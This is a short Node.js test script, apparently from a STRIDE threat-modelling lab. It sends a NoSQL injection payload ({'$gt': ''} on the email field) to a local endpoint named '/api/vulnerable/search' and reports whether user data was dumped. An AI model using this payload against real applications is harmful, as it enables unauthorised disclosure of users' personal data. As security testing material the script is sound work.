const http = require('http');

const runNoSqlInjectionTest = () => {
  console.log('\n--- STRIDE: INFORMATION DISCLOSURE (NoSQL Injection) ---');
  console.log('[*] Injecting payload {"$gt": ""} to dump user data...');

  const options = {
    hostname: 'localhost',
    port: 5000,
    path: '/api/vulnerable/search',
    method: 'POST',
    headers: { 'Content-Type': 'application/json' }
  };

  const data = JSON.stringify({
    query: { email: { "$gt": "" } } // Payload
  });

  const req = http.request(options, res => {
    let body = '';
    res.on('data', chunk => body += chunk);
    res.on('end', () => {
      console.log(`[+] Status Code: ${res.statusCode}`);
      if (res.statusCode === 200 && body.length > 50) {
        console.log(`[!] VULNERABILITY CONFIRMED: Database dumped successfully!`);
        // We only print a substring to avoid flooding terminal
        console.log(`[+] Extracted Data Snippet: ${body.substring(0, 150)}...`);
      } else {
        console.log(`[-] Injection failed or handled gracefully.`);
      }
    });
  });

  req.on('error', error => console.error(error));
  req.write(data);
  req.end();
};

runNoSqlInjectionTest();
